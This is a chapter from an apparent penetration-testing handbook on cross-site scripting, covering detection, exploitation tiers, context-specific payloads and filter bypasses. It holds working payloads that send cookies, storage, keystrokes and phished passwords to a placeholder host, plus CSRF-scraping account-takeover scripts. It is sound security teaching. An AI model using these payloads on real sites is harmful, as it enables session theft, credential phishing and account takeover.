# 03 — Cross-Site Scripting (XSS)

> **Level:** Zero → Research · **Impact:** Session/account takeover → privileged actions → worming → mass compromise · **CWE-79** · **OWASP A03:2021**

---

## TL;DR

XSS happens when untrusted data reaches a **browser parser as syntax**: HTML markup, an attribute, a URL scheme, a JavaScript string, a CSS value, or a DOM sink such as `innerHTML`. Unlike SQL injection, the "database" is the victim's browser, the "data" is their session, tokens, identity and origin, and the "query result" is any action the application will accept from them. The exploitation ladder is: **prove execution in the exact context → prove origin control (not just reflected markup) → steal or abuse sessions/tokens → act as the victim → turn one victim into many (privileged viewer, blind XSS, worm, cache poisoning)**. What works: **contextual output encoding + auto-escaping templates + a maintained sanitizer + Trusted Types + nonce-based CSP + `HttpOnly`/`SameSite` cookies**. Tag blocklists, `strip_tags`, and WAFs are speed bumps.

> **Authorized use only.** Blind XSS, worming and mass-target payloads touch other users' browsers. Use lab instances and accounts you own; in a bounty program, prove execution with a benign callback (`$COLLAB`) and stop before touching real sessions.

---

## 1. First principles

### 1.1 The broken trust boundary

A page is not a string; it is a **program** assembled from several grammars. The browser parses HTML into a DOM, resolves URLs, compiles inline JavaScript, applies CSS, and then the application's own JavaScript writes more strings into live DOM sinks (`innerHTML`, `eval`, `location`). Each grammar has its own metacharacters:

```html
<p>Hello, <?= $name ?></p>                      <!-- HTML text: < > & matter -->
<input value="<?= $name ?>">                    <!-- attribute: " and the tag's end matter -->
<a href="<?= $url ?>">open</a>                  <!-- URL: scheme (javascript:, data:) matters -->
<script>var user = "<?= $name ?>";</script>     <!-- JS string: " \ and </script> matter -->
<div style="color: <?= $color ?>">x</div>       <!-- CSS: ; } url() matter -->
<script>var cfg = <?= json_encode($cfg) ?>;</script> <!-- JSON-in-HTML: </script> and U+2028/9 matter -->
```

If `$name` is `x" autofocus onfocus="alert(document.domain)`, the second line becomes:

```html
<input value="x" autofocus onfocus="alert(document.domain)">
```

The input never was "a value". By the time the HTML parser sees it, it is an **attribute and an event handler**. The server concatenated data into a grammar it does not parse; the browser parsed the result with full script authority inside the site's origin.

The same problem exists entirely in the client. A single-page app reads `location.hash` and writes it into `innerHTML`; the server never sees the payload, so server-side filtering, WAFs, and request logging are blind to it.

### 1.2 Why output encoding is context-specific

Encoding is only safe when it neutralizes **every metacharacter of the grammar the data lands in**. The same encoding is wrong in the next context:

| Encoding applied | Safe in | Breaks in |
|---|---|---|
| HTML entity encoding (`<` → `&lt;`, `"` → `&quot;`) | HTML text, quoted attribute values | `<script>` blocks (entities are not decoded in raw text/script data); URL scheme checks (`javascript:` has no special chars to encode); event handler JS after the attribute is decoded |
| URL percent-encoding | URL query/path components | Not a JavaScript string encoder; does not stop `javascript:` if the whole URL is attacker-controlled |
| JavaScript string escaping (`\x27`, `\u0022`) | JS string literals and JSON values | Inserted into HTML text or attributes; does not stop `</script>` unless `<` is escaped as `\u003c` |
| CSS escaping | CSS values | Everywhere else |
| `strip_tags()` / `<script>` removal | Nothing reliably | Mutation XSS, attribute handlers, `javascript:` URLs, browser-vs-server parser differences |

The durable rule: **encode at the sink, for the sink, at the moment of output** — and prefer APIs that make the sink non-executable (text nodes, `textContent`, framework interpolation).

### 1.3 Variants map

| Variant | Where the payload lives | How it executes | Typical home |
|---|---|---|---|
| **Reflected** | One request (query, body, header, path) | Response echoes payload in an executable context | Search, error pages, redirects, 404, login "invalid user" |
| **Stored (persistent)** | Persisted server-side | Payload rendered to later viewers | Profiles, comments, tickets, file names/metadata, admin logs |
| **DOM-based** | Never leaves the browser (source → sink) | Client JS reads a source and writes to a sink | SPAs, `location.hash` routers, `innerHTML`, `postMessage` |
| **Reflected DOM** | Server reflects into a JS-reachable place, client JS sinks it | Server-side "sanitization" is cosmetic | `location.search` consumed by framework code |
| **Blind XSS** | Stored, executed later in a different UI for a different user (admin, support, bot) | Callback to you when an internal tool/headless browser renders it | Admin panels, CRM, log viewers, PDF screenshots, support tools |
| **Self-XSS** | Victim pastes payload into DevTools/console or into their own field | Executes only in victim's own session | Social engineering; real only when chained with something that executes it for them |
| **Mutation XSS (mXSS)** | Markup that is safe when parsed/serialized by a sanitizer | Re-parsing mutates it into executable markup | `innerHTML` round-trips, DOMPurify bypasses, server sanitize → client re-render |
| **Client-side template injection (CSTI)** | Template expression evaluated by Angular/Vue in the browser | Script execution in victim origin | `ng-app` + user HTML, Vue runtime compile of user input (adjacent to XSS; see [19-prototype-pollution-client-side.md](19-prototype-pollution-client-side.md)) |

### 1.4 Execution surfaces inside the browser

Understanding what an "XSS" can do requires knowing the victim's privilege surface:

- **Origin-bound data**: cookies without `HttpOnly`, `localStorage`, `sessionStorage`, `IndexedDB`, Cache Storage, service-worker registrations.
- **The page itself**: full DOM read (`document.body.innerText`, hidden CSRF inputs, API keys in inline config), form fields, password managers may autofill into injected fields on user interaction.
- **Authenticated requests**: any same-origin `fetch`/XHR automatically carries cookies and can read responses (unless CORS applies cross-origin; same-origin is unrestricted). This is why XSS is usually equivalent to "the attacker has the victim's session".
- **Browser features**: clipboard read via `navigator.clipboard` (often permission-gated), geolocation/permissions (prompt), WebRTC local IP hints, `postMessage` to openers/iframes, `window.open`, navigation, history manipulation.
- **Implicit capabilities**: `localStorage`-stored JWTs are readable; `HttpOnly` cookies are not readable via `document.cookie` but are still **sent** with attacker-initiated same-origin requests.
- **The user's eyes**: arbitrary UI (fake login, "session expired, re-enter password"), keylogging, phishing, clipboard manipulation, permission prompts.

### 1.5 Root causes

1. **String-concatenated HTML** in templates and server code: `"<div>" + name + "</div>"`, `render_template_string("Hi " + name)`, `return "<h1>" + q + "</h1>"`.
2. **Unsafe template escapes**: `|safe`, `Markup()`, `v-html`, `dangerouslySetInnerHTML`, `[innerHTML]`, `bypassSecurityTrustHtml`, `{!! $html !!}`, Twig `|raw`, `<%- %>` (EJS), Pug `!=`, Handlebars triple braces `{{{ }}}`.
3. **Client-side DOM sinks fed by controllable sources**: `el.innerHTML = location.hash`, `eval(location.search)`, `$('.x').html(decodeURIComponent(name))`.
4. **Wrong sanitizer / sanitizer at the wrong stage**: sanitize HTML then place it inside an attribute or JS string; sanitize server-side then re-serialize client-side; outdated sanitizer.
5. **URL scheme trust**: rendering `href`, `src`, `action`, `formaction`, `srcdoc` without enforcing `http:`, `https:`, `mailto:` (or relative) at output time.
6. **Markdown / rich-text pipelines** that allow raw HTML by default (`marked`, `markdown-it` with `html: true`, `Showdown`, `commonmark` raw HTML, WYSIWYG editors saving HTML).
7. **Trusting non-HTTP-Only headers and browser-relayed data**: `User-Agent`, `Referer`, `X-Forwarded-For` rendered in dashboards/log viewers; `postMessage` data from any origin; JS modifyable fields (`window.name`, `location.hash`).
8. **Encoding/decoding mismatches**: server HTML-encodes then client decodes before `innerHTML`; double-decoding; charset confusion (legacy UTF-7/charset not declared, `Content-Type` sniffing).

---

## 2. Where it lives

| Surface | Entry mechanism | Why it matters |
|---|---|---|
| Search / filters / 404 / error pages | Query param reflected in HTML text or "no results for `<b>X</b>`" | Fast reflected tests; often unauthenticated |
| Login / registration / reset messages | Username or email echoed on failure or in `?next=`/`?redirect=` | Pre-auth; login page has high trust |
| Profile fields, comments, reviews, tickets, chat | Stored, rendered to others | Persistent; victim may be admin/support |
| File upload names and metadata | Filename, EXIF `Artist`/`Comment`, PDF title, SVG contents | Rendered in file managers, admin panels, preview tools |
| Markdown / rich-text editors / wiki pages | Raw HTML passthrough, permissive allowlists | Sanitizer bypass and mXSS surface |
| Admin panels and internal tools | Log viewers, order notes, audit trails, customer data | Blind XSS jackpot: privileged session in a weakly-defended UI |
| Support / CRM / ticketing | Incoming email bodies, names, ticket subjects | Blind XSS into corporate tools |
| Blog/CMS themes, page builders, custom widgets | Admin-editable templates or "HTML blocks" | Stored XSS with admin/author roles; sometimes SSTI |
| Headers and cookies (reflected) | `User-Agent`, `Referer`, `X-Forwarded-For`, `X-Error`, language cookie | Reflected in debug/analytics pages; WAFs often ignore |
| URL fragments / query in SPAs | `location.hash`, `location.search`, `window.name`, `history.state` | Pure DOM XSS: server never sees it |
| `postMessage` / `addEventListener('message')` | Cross-window messages from openers/popups/iframes | Origin-check bugs become DOM XSS |
| JSON/JSONP embedded in HTML | JSON serialized into `<script>` without escaping `<`, `>`, `&`, `/` | `</script>` breakout, script execution |
| PDF / invoice / report generators | User HTML rendered by headless browser or HTML-to-PDF engine | Stored XSS in PDF renderer; often SSRF/file read chains |
| Email templates and notifications | User names/content injected into HTML email | Client-specific XSS (webmail) and tracking beacons |
| API responses rendered by clients | JSON fields consumed by web/mobile/desktop apps and loaded into webviews | Stored/DOM XSS where the server's `Content-Type` is `application/json` and no HTML escaping happens |
| Webhooks / integrations / imported content | Third-party data stored and displayed | Trust boundary collapse: partner data treated as safe |

---

## 3. Detection ladder

### Level 0 — Recognize the signs

- Input appears in the response, **in a browser-renderable form**. Compare response `Content-Type`: `application/json`, `text/plain`, `text/csv` with `X-Content-Type-Options: nosniff` are not directly XSS; JSON is only XSS if a client sinks it into HTML.
- The reflection shows which characters survive: if `<`, `>`, `"`, `'` appear raw and unencoded, a context may be startable. If they become `&lt;`, `&quot;`, `&#39;`, the app is at least HTML-encoding — check the **other** contexts.
- Look at **where** in the HTML the reflection sits: between tags, inside an attribute, inside `<script>`, inside an `href`, inside a comment, inside a JS variable, in a `<textarea>`/`<title>`/`<xmp>`/`<noscript>` raw-text element.
- Framework clues (React, Angular, Vue, Next.js, Rails, Django, Flask, Laravel, Spring, Thymeleaf) tell you which default escaping is in play, but user-content fields, `dangerouslySetInnerHTML`, markdown renderers and `sanitize()` calls can bypass defaults.
- Response headers: `Content-Security-Policy` (inline? nonce? strict-dynamic? allowlist?), `Set-Cookie` (`HttpOnly`, `Secure`, `SameSite`), `X-Content-Type-Options`.
- Client-side signs: strings like `innerHTML`, `outerHTML`, `document.write`, `eval`, `location.hash`, `postMessage`, `$(...)` in JS bundles; URL parameters never sent to the server but changing behavior.

### Level 1 — Canary probes

Start with a unique alphanumeric canary (no metacharacters) to find **where** input lands, then probe metacharacters one class at a time.

```http
GET /search?q=XSSCANARY7f3a HTTP/1.1
Host: $HOST

GET /search?q=XSSCANARY7f3a%22%27%3C%3E%60%3D HTTP/1.1
Host: $HOST
```

```bash
# Find and print every reflection with 60 chars of context
curl -sk "https://$TARGET/search?q=XSSCANARY7f3a" | grep -o '.\{0,60\}XSSCANARY7f3a.\{0,60\}'
# Same with metacharacters (URL-encoded: " ' < > ` =)
curl -sk "https://$TARGET/search?q=XSSCANARY7f3a%22%27%3C%3E%60%3D" | grep -o '.\{0,80\}XSSCANARY7f3a.\{0,80\}'
# Check headers too
curl -ski "https://$TARGET/search?q=XSSCANARY7f3a&cb=1" | sed -n '1,25p'
```

Interpret the metacharacter probe per context:

```html
<!-- Raw in HTML text: < and > survive -->
<p>XSSCANARY7f3a"'<>`=</p>

<!-- Double-quoted attribute: the value is cut at " and new attributes appear -->
<input value="XSSCANARY7f3a"'<>`="">

<!-- HTML-encoded everywhere: no breakout here, look elsewhere -->
<p>XSSCANARY7f3a&quot;&#39;&lt;&gt;`=</p>

<!-- Inside a JS string: check whether ' or " is escaped and whether < survives -->
<script>var q = "XSSCANARY7f3a\"'<>`=";</script>

<!-- Inside href: check whether the scheme position is controllable -->
<a href="/search?q=XSSCANARY7f3a">...</a>
```

Probe list to try in each parameter and header: `"`, `'`, `<`, `>`, `` ` ``, `=`, `{{`, `${`, `</script>`, `javascript:`, `"><img src=x onerror=alert(1)>`, `' onmouseover='alert(1)`. Also test: JSON bodies (`{"name":"canary"}`), path segments (`/users/canary`), filenames, `X-Forwarded-Host`, `Origin`, `Referer`, custom headers rendered in admin/debug pages.

> **Negative-control rule:** a 200 response containing your `<script>` text is not XSS until you show a browser parsed it as markup and executed it (or demonstrably created an executable DOM node). Use `alert(document.domain)` or a callback to `$COLLAB` as proof, not a `grep` of the response.

### Level 2 — Confirm execution in a browser

Use Burp Repeater's browser-rendered response, or copy the URL into a browser with DevTools open. Avoid relying on the HTML source alone.

```js
// Minimal proof — shows the executing origin, not just "1"
alert(document.domain);
// Non-blocking alternative for automated/bot contexts
console.log('XSS:' + document.domain);
```

Quick context-specific proofs:

```html
<!-- HTML text -->
<img src=x onerror=alert(document.domain)>
<script>alert(document.domain)</script>

<!-- Double-quoted attribute -->
" autofocus onfocus="alert(document.domain)

<!-- Single-quoted attribute -->
' autofocus onfocus='alert(document.domain)

<!-- Unquoted attribute -->
x autofocus onfocus=alert(document.domain)

<!-- URL attribute -->
javascript:alert(document.domain)

<!-- JS string (single-quoted) -->
';alert(document.domain)//

<!-- JS template literal -->
${alert(document.domain)}

<!-- Raw-text breakout anywhere inside <script> -->
</script><script>alert(document.domain)</script>
```

If `alert()` is suppressed (some automated browsers/bots stub it), fall back to a DOM side effect visible in the response or a network beacon:

```html
<img src=x onerror="document.body.dataset.xss='1'">
<img src=x onerror="fetch('https://$COLLAB/proof?d='+document.domain)">
<svg onload="fetch('https://$COLLAB/svg')">
```

### Level 3 — Characterize the execution

Before escalating, answer:

| Question | How to check | Why it matters |
|---|---|---|
| Which contexts reflect? | Repeat Level 1–2 per parameter, per insertion point | A field may be safe in the search box but unsafe in the "profile summary" widget |
| What is filtered/encoded? | View source; identify entity encoding, attribute stripping, tag removal, WAF 403 pages | Determines whether you need bypass work at all |
| What does CSP allow? | `Content-Security-Policy` header/meta; `script-src`, `nonce`, `strict-dynamic`, `base-uri`, `object-src`, `require-trusted-types-for` | Inline payloads fail under strict CSP; external script hosts/JSONP may still work (see [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md)) |
| Is the session cookie `HttpOnly`? | `Set-Cookie` header; `document.cookie` in the executing context | Cookie theft may be blocked; token theft, CSRF-token scraping, forced actions still work |
| Where is it stored and who sees it? | Submit, then open as another user/role/admin/headless bot | Distinguishes reflected from stored/blind and defines victim privilege |
| Is a sanitizer in the loop? | Markup changes shape (tags dropped, attributes removed, comments inserted) after submission vs before render | You are now in sanitizer/mXSS territory, not filter bypass |
| Is the reflection client-side? | Payload absent from server response but present in DOM; `view-source` vs DevTools Elements | DOM XSS requires source→sink tracing, not server-side context guessing |
| Does the character count/length matter? | Truncation at N chars | Long payloads need shrinking or loading an external script |

### Level 4 — Advanced and edge cases

- **DOM source→sink tracing**: diff the DOM before/after injecting a unique marker into every source; use DOM breakpoints or instrument sinks; follow decode chains (`decodeURIComponent`, `atob`, `JSON.parse`, `replace`).
- **`postMessage` sinks**: look for `window.addEventListener('message', ...)` without origin checks, or `e.origin.indexOf(...)`/regex bypasses; test from an attacker page opened via `window.open` or embedded iframe.
- **Mutation XSS**: feed sanitized HTML that round-trips through `innerHTML` twice (sanitize → store → client re-parses/serializes → `innerHTML`); namespace conflicts (`<math>`, `<svg>`, `<style>`, `<table>`, `<mglyph>`, `<noscript>`) change how the second parser nests tags.
- **Framework sinks**: `dangerouslySetInnerHTML`, `v-html`, `[innerHTML]` with `bypassSecurityTrust*`, jQuery `$(userInput)` / `.html()` / `.append()`, Angular template compilation of user content.
- **Non-HTML surfaces**: SVG uploads rendered standalone, PDF/JPG generation by headless Chrome, email HTML, Electron/webview shells loading remote content.
- **Header/WAF interplay**: reflections that the WAF "cleans" only for its own signature (e.g., strips `<script>` but leaves `<img onerror>`); JSON-escaped reflections where `\u003c` isn't used.

---

## 4. Exploitation ladder

Escalate one step at a time. Each tier increases intrusiveness; stop at the minimum that proves the finding's real impact.

### Tier 0 — Minimal proof (safe)

Goal: prove script execution in the target origin with no data access.

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
```

Report: "Reflected/stored/DOM XSS on `<endpoint>` — arbitrary JavaScript executes in the origin of `$HOST` when a victim loads the crafted URL/record. Proof: `alert(document.domain)` executes (screenshot + raw request)."

### Tier 1 — Session, token, and browser-storage theft

Only if authorized to demonstrate data access; redact values; do not retain real credentials.

**Cookies.** `document.cookie` exposes only non-`HttpOnly` cookies for the current path/domain.

```html
<script>new Image().src='https://$COLLAB/c?d='+encodeURIComponent(document.cookie)</script>
<img src=x onerror="fetch('https://$COLLAB/c?d='+encodeURIComponent(document.cookie),{mode:'no-cors'})">
```

If the cookie is `HttpOnly`, that does not end the assessment. The script still runs in the origin and can:

- Read tokens from `localStorage`/`sessionStorage`/`IndexedDB`/in-memory page config.
- Read the DOM: CSRF tokens, hidden fields, API keys, user PII, one-time tokens in pages.
- Issue authenticated same-origin requests (`fetch('/api/me')`, `fetch('/account/settings')`).

**Web storage and DOM scraping.**

```js
// Dump storage keys (redact before reporting)
fetch('https://$COLLAB/storage', {method:'POST', mode:'no-cors', body: JSON.stringify({
  ls: Object.assign({}, localStorage),
  ss: Object.assign({}, sessionStorage),
  page: location.href,
  title: document.title
})});

// Read a CSRF token from a meta tag / hidden input and call a same-origin API
const t = document.querySelector('meta[name=csrf-token]')?.content ||
          document.querySelector('input[name=csrf_token]')?.value || '';
fetch('/api/account/email', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json','X-CSRF-Token':t},
  body: JSON.stringify({email:'attacker@$ATTACKER'})});
```

**XSS versus `HttpOnly`.** `HttpOnly` stops `document.cookie` theft. It does not stop: authenticated same-origin actions, CSRF-token scraping, reading token-bearing DOM, browser-storage tokens, WebSocket hijacking (if tokens are in URL/JS), or credential phishing in-page. Historically, `document.cookie` was also read by sending a `TRACE` request via `XMLHttpRequest` (Cross-Site Tracing, XST) when the server echoed headers and the browser allowed `TRACE`; modern browsers block `TRACE`/`TRACK` in `fetch`/XHR, so treat XST as a legacy check ("is `TRACE` enabled on the server?"), not a default bypass.

### Tier 2 — Forced actions and CSRF-token bypass

XSS defeats CSRF defenses because the payload reads tokens from the page and sends requests from the victim's origin.

```js
// Generic CSRF-token scraping + form submit (adjust names/paths to the target)
(async () => {
  const html = await (await fetch('/account/settings', {credentials:'include'})).text();
  const doc = new DOMParser().parseFromString(html, 'text/html');
  const token = doc.querySelector('input[name="csrf_token"], meta[name="csrf-token"]')?.content
             || doc.querySelector('input[name="csrf_token"]')?.value;
  const body = new URLSearchParams({csrf_token: token, email: 'attacker@$ATTACKER'});
  await fetch('/account/email', {method:'POST', credentials:'include',
    headers:{'Content-Type':'application/x-www-form-urlencoded'}, body});
})();
```

```js
// Same-origin API calls: cookies ride along, responses are readable
fetch('/api/v1/users/me', {credentials:'include'}).then(r=>r.text())
  .then(d=>fetch('https://$COLLAB/me', {method:'POST', mode:'no-cors', body:d}));

// Token in localStorage, sent as Authorization header
fetch('/api/private', {headers:{Authorization:'Bearer '+localStorage.getItem('access_token')}})
  .then(r=>r.json())
  .then(d=>navigator.sendBeacon('https://$COLLAB/private', JSON.stringify(d)));
```

**Account takeover paths via forced actions** (authorization-dependent, use a test account you own):

- Email change then password reset → attacker-controlled mailbox → ATO.
- Add MFA device / passkey / OAuth app / API key / secondary user → persistent access.
- Change password (if current-password is not required; if it is, keylogging/phishing below).
- Grant OAuth/SSO consent to attacker app; modify webhook URLs; add admin user (if victim is admin).
- Business-logic abuse: transfer, wire, delete, export, invite, share, chmod.

### Tier 3 — Interactive compromise: UI, phishing, keylogging, admin bots

**In-page keylogger** (phishing overlay; authorized tests only, e.g., to prove that a sensitive field can be captured):

```html
<style>#xk{position:fixed;inset:0;background:#fff;z-index:99999;padding:40px;font:16px sans-serif}</style>
<div id=xk><h2>Session expired — please sign in again</h2>
  <form action="https://$COLLAB/phish" method="POST">
    <input name=u placeholder="Email" autocomplete="username"><br>
    <input name=p type=password placeholder="Password" autocomplete="current-password"><br>
    <button>Sign in</button>
  </form></div>
```

A quieter variant exfiltrates only the fields you were authorized to capture from an existing legitimate form:

```js
document.querySelectorAll('input').forEach(i => i.addEventListener('input',
  () => fetch('https://$COLLAB/k?n='+encodeURIComponent(i.name)+'&v='+encodeURIComponent(i.value), {mode:'no-cors'})));
```

**Fake login warnings.** Showing a realistic re-auth modal is the highest-conversion use of XSS on a site where password managers autofill. It also highlights why CSP/encoded output matters more than "our cookies are HttpOnly".

**Admin bot / privileged viewer.** Many apps have bots (report review, support preview, PDF export, "contact us" preview) that visit attacker content with a privileged session. Detect bot behavior with callbacks (`$COLLAB` hits with internal `User-Agent`, different timing/IP if you have a collaborator) and then execute same-origin fetches in the *bot's* session:

```html
<script>
fetch('/admin/users?format=json', {credentials:'include'}).then(r=>r.text())
  .then(d=>fetch('https://$COLLAB/bot-admin?d='+encodeURIComponent(d), {mode:'no-cors'}));
</script>
```

If the bot's cookies are `HttpOnly` (common), the payload's value is **origin privilege**, not cookie theft: read admin pages, scrape CSRF tokens, perform admin actions, access internal-only routes.

### Tier 4 — Systemic impact (concept only; requires explicit scope)

- **Blind XSS** — stored payload fires in internal/administrative tools you cannot see.
- **XSS worm** — self-propagating stored XSS: payload reads the current user's CSRF token/API key, posts a copy of itself to every writable content surface (profile, comments, messages, "share with team") via the victim's session, and repeats. Feasibility depends on writable surfaces + absence of CSRF/Origin checks for JSON APIs; modern SPAs with `SameSite=Strict`/token-bound APIs reduce spread but do not eliminate it. Never build or release a worm against real users; the conceptual test is "can a payload create content that renders as stored XSS for another user?"
- **XSS → cache poisoning / mass XSS** — an unkeyed or reflected payload cached by CDN/proxy escalates from "one victim clicks a link" to "every visitor gets exploited". See [17-cache-poisoning-deception.md](17-cache-poisoning-deception.md) and [chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md).
- **XSS → SSRF-ish internal fetch** — the victim's browser lives inside the corporate network. From JS you can attempt cross-origin requests to internal hosts (`http://10.x`, `http://169.254.169.254/latest/meta-data/`) but modern browsers' CORS, Private Network Access, mixed-content and CSP `connect-src` rules frequently block reads and sometimes requests. Useful blind probes still exist where the browser is on the same private network: `<script src>`/`<img>` load or error timing, CORS-permissive internal services, JSONP endpoints, DNS rebinding (lab-only). Treat this as a recon aid, not a reliable SSRF replacement.
- **Service worker / persistence** — if the origin is served over HTTPS and the app permits it, a malicious registration can survive navigation and intercept requests. That is a step beyond minimal proof; demonstrate only with explicit written authorization and clean up (`navigator.serviceWorker.getRegistrations().then(rs => rs.forEach(r => r.unregister()))`).

---

## 5. Contexts and payloads

### 5.1 Context → payload map

| Context | Template example | Breakout payload | Mechanism |
|---|---|---|---|
| HTML text | `<p>$q</p>` | `<img src=x onerror=alert(1)>` or `<script>alert(1)</script>` | Starts a new element/script |
| Attribute, double-quoted | `<input value="$q">` | `" autofocus onfocus="alert(1)` | `"` ends the value; injects attributes |
| Attribute, single-quoted | `<a title='$q'>` | `' autofocus onfocus='alert(1)` | Same with `'` |
| Attribute, unquoted | `<input value=$q>` | `x autofocus onfocus=alert(1)` | Space starts a new attribute; `>` ends the tag |
| Attribute name position | `<div $q>` | `onmouseover=alert(1)` or `autofocus onfocus=alert(1)` | Inject whole attribute |
| URL attribute, no scheme validation | `<a href="$q">` | `javascript:alert(1)` | Scheme executes on activation |
| URL attribute, scheme blocklist | `<a href="$q">` (`javascript` filtered) | `java&#x09;script:alert(1)` or `javascript&colon;alert(1)` | Entities decode first; URL parser strips tab/newline |
| JS string, single-quoted | `<script>var x='$q'</script>` | `';alert(1)//` | Closes string; `//` comments the tail |
| JS string, double-quoted | `<script>var x="$q"</script>` | `";alert(1)//` | Same with `"` |
| JS template literal | ``<script>var x=`$q`</script>`` | `${alert(1)}` or `` `;alert(1)// `` | `${}` evaluates expressions |
| Event handler attribute | `<button onclick="go('$q')">` | `');alert(1)//` (HTML entities allowed: `&#39;)`) | The whole attribute value is JavaScript |
| CSS declaration / `<style>` block | `<div style="color:$q">` | `red;background:url(//$COLLAB/c)`; inside `<style>` use `</style><script>alert(1)</script>` | CSS exfil/UI; raw `</style>` escapes the style element |
| HTML comment | `<!-- $q -->` | `--><script>alert(1)</script><!--` | `-->` (or `--!>`) closes the comment |
| Anywhere inside `<script>` raw text | `<script>var a=1;$q</script>` | `</script><script>alert(1)</script>` | HTML tokenizer ends the script at `</script`, regardless of JS syntax |
| JSON embedded in HTML | `<script>var cfg = $json;</script>` | String value `</script><script>alert(1)</script>` (or `\u003c/script\u003e` when JSON-safe) | Script closes before JSON is parsed; `<` must be `\u003c` |
| `<textarea>`, `<title>`, `<xmp>` | `<textarea>$q</textarea>` | `</textarea><script>alert(1)</script>` or `</textarea><img src=x onerror=alert(1)>` | Matching end tag closes RCDATA/raw-text |
| `<iframe srcdoc>` | `<iframe srcdoc="$q">` | `"><script>alert(parent.document.domain)</script>` | Attribute HTML-decoded, then parsed as same-origin document |
| `<noscript>` | `<noscript>$q</noscript>` | `</noscript><img src=x onerror=alert(1)>` | With scripting on, contents are raw text; end tag exits it |

### 5.2 Context notes that decide success

**URL attributes (`href`, `src`, `action`, `formaction`, `data`, `xlink:href`).** The browser resolves the URL after HTML-decoding attribute entities, stripping leading/trailing C0 controls and spaces, and removing ASCII tab/newline characters **anywhere** in the scheme. All of these reach `javascript:`:

```html
<a href="javascript:alert(1)">x</a>
<a href="JaVaScRiPt:alert(1)">x</a>
<a href="java&#x09;script:alert(1)">x</a>
<a href="java&Tab;script&colon;alert(1)">x</a>
<a href="&#106;avascript:alert(1)">x</a>
<a href="&#x6a;avascript&#58;alert(1)">x</a>
```

Percent-encoding the scheme (`%6aavascript:`), prepending spaces in a way the filter doesn't see but the parser strips, or using a `data:` URL does **not** execute script in the page's origin. `data:text/html,<script>alert(1)</script>` gives an opaque origin (no victim cookies/DOM), so it is useful for phishing/beaconing, not session abuse. If the app checks the scheme with a proper allowlist (`http:`, `https:`, `mailto:`, relative paths) and applies it to every URL-bearing attribute, move to another sink (`formaction`, `<object data>`, `<iframe srcdoc>`, event handlers).

**`<script>` blocks.** The HTML tokenizer searches for `</script` (case-insensitive, allowed whitespace before `>`), so `</script><script>alert(1)</script>` breaks out of *any* inline script, even inside a JS string or comment. Also useful when quotes are escaped:

```js
// Inside a JS string, if quotes are not escaped:
';alert(1)//
";alert(1)//
// Inside a template literal:
${alert(1)}
```

If the script is an external `.js` file, HTML breakout is unavailable; you need a quote/newline/expression breakout that leaves valid JS.

**JSON embedded in HTML.** `<script>var cfg = {"name":"$q"};</script>` is an HTML context, not a JSON context: `</script>` terminates the element before the JS engine parses it. Python's `json.dumps` and many serializers leave `<` untouched. Escape `<`, `>`, `&` as `\u003c`, `\u003e`, `\u0026` (Flask's `tojson`, Rails, Go's `encoding/json` with `SetEscapeHTML(true)` do HTML-safe escaping; PHP `json_encode` escapes `/` by default which neutralizes `</script>` unless `JSON_UNESCAPED_SLASHES` is set). U+2028/U+2029 are valid in JS strings since ES2019 and are no longer a breakout.

**Event handler attributes.** If the injection lands inside an existing executable attribute (`onclick="go('$q')"`), the attribute value is first HTML-decoded, then compiled as JavaScript. Both quote styles work, and HTML entities may slip past filters looking for quotes or parentheses:

```html
<button onclick="go('&#39;);alert(1)//')">x</button>
<img src=x onerror="alert&#40;document.domain&#41;">
<img src=x onerror="window['al'+'ert'] (1)">
```

**CSS contexts.** In modern browsers CSS does not execute JavaScript (`url(javascript:)`, `expression()` are dead). CSS injection still matters: attribute exfiltration via selectors (`input[name=csrf][value^=a]{background:url(//$COLLAB/a)}`), UI redress, blind data leakage. Inside `<style>` blocks or `style` attributes, the bigger prize is breaking out with `</style><script>…` (inside `<style>`) or injecting a new style/attribute (inside `style="…"`).

---

## 6. Bypass matrix

| Defense / filter | What it blocks | Bypass principle | Example |
|---|---|---|---|
| `<script>` tag blacklist | Literal `script` tags | Alternate executable elements and handlers | `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>` |
| Tag name allowlist (known tags only) | Unknown/unsafe tags | Global handlers on any element; text-bearing tags with injected attributes | `<details open ontoggle=alert(1)>`, `<input autofocus onfocus=alert(1)>` |
| `on*` attribute regex blacklist | `onerror`, `onload` | Alternate handlers, whitespace/slash tokenization, other execution vectors | `<svg/onload=alert(1)>`, `<iframe srcdoc="<script>alert(1)</script>">` |
| `javascript:` substring filter | `javascript:` | Entity/whitespace obfuscation; alternate attributes | `java&#x09;script:alert(1)`, `formaction="javascript:alert(1)"` |
| Keyword blacklist (`alert`, `eval`, `document`) | Common identifiers | Indirection via bracket access, encodings, `this`/`self`/`top` | `window['al'+'ert'] (1)`, `top['docum'+'ent'].domain`, `eval(atob('YWxlcnQoMSk='))` |
| Parentheses filter | Function calls | Tagged templates, `throw`/`onerror` tricks, `location=` assignment | `onerror="alert`1`"`, `onerror="throw onerror"`, `<svg onload=location=name>` |
| Quote encoding | `"` and `'` breakouts | Unquoted attribute context, comment/script breakouts, backticks | `<svg onload=alert(1)>` in unquoted attr; `</script>` breakout |
| Angle bracket encoding/removal | New tags | Existing attribute injection; JS string breakout inside current `<script>` | `" autofocus onfocus="alert(1)`, `';alert(1)//` |
| Space filter | Spaces in tags | `/` between tag and attr, newlines/tabs, comment separators | `<svg/onload=alert(1)>`, `<img%09src=x%09onerror=alert(1)>` |
| Length limit | Long payloads | Short payloads; load an external script; `import`/`fetch` beacon | `<svg onload=import('//$COLLAB/x.js')>`, `<script src=//$COLLAB/x.js>` |
| `HttpOnly` cookies | `document.cookie` session theft | Token/DOM scraping, same-origin forced actions, CSRF-token bypass | `fetch('/api/me',{credentials:'include'})` |
| CSP `script-src 'self'` + no nonce | Inline and off-origin scripts | Same-origin JSONP/upload/script gadgets, DOM XSS via existing scripts, `base-uri` hijack | See [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md) |
| Sanitizer (DOMPurify, server allowlist) | Dangerous markup | mXSS/namespace confusion, config audit, post-sanitize re-render, wrong context | Section 6.3 |
| Reflected-only WAF (CRS, vendor) | Known signatures in request | Encodings the app decodes later, JSON body, HTTP/2, parameter pollution | See [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md) |
